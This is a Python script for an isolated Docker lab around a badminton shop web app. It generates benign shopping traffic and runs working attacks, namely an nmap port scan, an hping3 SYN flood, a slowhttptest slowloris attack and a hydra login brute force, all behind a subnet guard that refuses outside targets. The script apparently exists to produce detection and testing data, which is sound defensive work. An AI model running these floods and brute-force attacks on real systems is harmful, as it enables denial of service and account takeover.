"""Lab-only traffic & attack generator for the isolated badminton shop Docker network.

Safety guard: refuses to run against any target IP or hostname that does not
resolve inside the isolated lab subnet (default 172.28.0.0/24).
"""
from __future__ import annotations

import argparse
import ipaddress
import shutil
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path

DEFAULT_LAB_CIDR = "172.28.0.0/24"
DEFAULT_TARGET = "172.28.0.10"
WORDLIST_PATH = Path(__file__).resolve().parent / "wordlist.txt"


class TargetRefusedError(ValueError):
    """Raised when a target falls outside the isolated lab network."""


def validate_lab_target(
    target: str,
    allowed_cidr: str = DEFAULT_LAB_CIDR,
    resolver=socket.getaddrinfo,
) -> str:
    """Resolve `target` and verify every resolved IPv4 address lies inside `allowed_cidr`.

    Returns the validated IPv4 string or raises TargetRefusedError.
    """
    raw = (target or "").strip()
    if not raw:
        raise TargetRefusedError("Refused: empty target.")
    if "://" in raw or "/" in raw or ":" in raw:
        raise TargetRefusedError(f"Refused: pass a bare IP or hostname, not URL/port '{raw}'.")

    net = ipaddress.ip_network(allowed_cidr, strict=False)

    def _check_ip(ip_str: str) -> str:
        try:
            addr = ipaddress.ip_address(ip_str)
        except ValueError as exc:
            raise TargetRefusedError(f"Refused: invalid IP '{ip_str}'.") from exc
        if addr.version != 4 or addr not in net:
            raise TargetRefusedError(
                f"Refused: target {ip_str} is outside isolated lab network {net}."
            )
        if addr == net.network_address or addr == net.broadcast_address:
            raise TargetRefusedError(f"Refused: {ip_str} is a network/broadcast address.")
        if addr.is_loopback or addr.is_link_local or addr.is_multicast:
            raise TargetRefusedError(f"Refused: {ip_str} is not a valid lab container address.")
        return str(addr)

    try:
        ipaddress.ip_address(raw)
        return _check_ip(raw)
    except ValueError:
        pass

    try:
        infos = resolver(raw, None, socket.AF_INET, socket.SOCK_STREAM)
    except socket.gaierror as exc:
        raise TargetRefusedError(f"Refused: cannot resolve hostname '{raw}': {exc}") from exc
    if not infos:
        raise TargetRefusedError(f"Refused: hostname '{raw}' returned no IPv4 addresses.")

    resolved_ips = sorted({info[4][0] for info in infos})
    for ip_str in resolved_ips:
        _check_ip(ip_str)
    return resolved_ips[0]


def _run_tool(cmd: list[str]) -> int:
    exe = shutil.which(cmd[0])
    if exe is None:
        print(f"[error] required tool '{cmd[0]}' not found in PATH", file=sys.stderr)
        return 127
    print(f"[lab-attack] running: {' '.join(cmd)}", flush=True)
    res = subprocess.run(cmd, check=False)
    return res.returncode


def run_benign(ip: str, port: int, rounds: int) -> int:
    base = f"http://{ip}:{port}"
    print(f"[lab-attack] generating {rounds} benign shopping sessions against {base}", flush=True)
    for i in range(rounds):
        jar = CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
        try:
            opener.open(f"{base}/", timeout=5).read()
            opener.open(f"{base}/api/products?q=yonex", timeout=5).read()
            opener.open(f"{base}/product/astrox-99", timeout=5).read()
            login_data = urllib.parse.urlencode({"username": "alice", "password": "badminton123"}).encode()
            opener.open(urllib.request.Request(f"{base}/login", data=login_data, method="POST"), timeout=5).read()
            cart_data = urllib.parse.urlencode({"product_id": "astrox-99", "qty": "1"}).encode()
            opener.open(urllib.request.Request(f"{base}/cart/add", data=cart_data, method="POST"), timeout=5).read()
            opener.open(urllib.request.Request(f"{base}/cart/checkout", data=b"", method="POST"), timeout=5).read()
        except urllib.error.URLError as exc:
            print(f"[benign] round {i + 1} error: {exc}", file=sys.stderr)
            return 1
        time.sleep(0.3)
    return 0


def run_scan(ip: str, port: int) -> int:
    return _run_tool(["nmap", "-sT", "-Pn", "-p", f"1-1024,{port}", ip])


def run_synflood(ip: str, port: int, count: int) -> int:
    return _run_tool(["hping3", "-S", "-p", str(port), "-c", str(count), "--fast", ip])


def run_slowloris(ip: str, port: int, duration: int) -> int:
    return _run_tool(
        [
            "slowhttptest",
            "-c",
            "150",
            "-H",
            "-i",
            "2",
            "-r",
            "30",
            "-t",
            "GET",
            "-u",
            f"http://{ip}:{port}/",
            "-p",
            "3",
            "-l",
            str(duration),
        ]
    )


def run_bruteforce(ip: str, port: int, wordlist: Path) -> int:
    return _run_tool(
        [
            "hydra",
            "-I",
            "-l",
            "alice",
            "-P",
            str(wordlist),
            "-t",
            "4",
            "-f",
            ip,
            "-s",
            str(port),
            "http-post-form",
            "/login:username=^USER^&password=^PASS^:Invalid username or password",
        ]
    )


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Isolated lab traffic & attack generator")
    ap.add_argument(
        "--mode",
        required=True,
        choices=["benign", "scan", "synflood", "slowloris", "bruteforce", "all"],
        help="Traffic or attack scenario to run inside the isolated lab",
    )
    ap.add_argument("--target", default=DEFAULT_TARGET, help="Lab container IP or hostname (must be in 172.28.0.0/24)")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--cidr", default=DEFAULT_LAB_CIDR, help="Allowed isolated Docker subnet CIDR")
    ap.add_argument("--rounds", type=int, default=5, help="Benign browsing rounds")
    ap.add_argument("--count", type=int, default=400, help="Packet count for hping3 synflood")
    ap.add_argument("--duration", type=int, default=15, help="Duration seconds for slowhttptest")
    args = ap.parse_args(argv)

    try:
        ip = validate_lab_target(args.target, allowed_cidr=args.cidr)
    except TargetRefusedError as exc:
        print(f"SECURITY GUARD: {exc}", file=sys.stderr)
        return 2

    print(f"[lab-attack] verified isolated lab target {args.target} -> {ip} (subnet {args.cidr})", flush=True)
    if args.mode == "benign":
        return run_benign(ip, args.port, args.rounds)
    if args.mode == "scan":
        return run_scan(ip, args.port)
    if args.mode == "synflood":
        return run_synflood(ip, args.port, args.count)
    if args.mode == "slowloris":
        return run_slowloris(ip, args.port, args.duration)
    if args.mode == "bruteforce":
        return run_bruteforce(ip, args.port, WORDLIST_PATH)

    # all
    for fn in (
        lambda: run_benign(ip, args.port, args.rounds),
        lambda: run_scan(ip, args.port),
        lambda: run_slowloris(ip, args.port, args.duration),
        lambda: run_bruteforce(ip, args.port, WORDLIST_PATH),
        lambda: run_synflood(ip, args.port, args.count),
    ):
        rc = fn()
        if rc != 0:
            return rc
        time.sleep(2)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
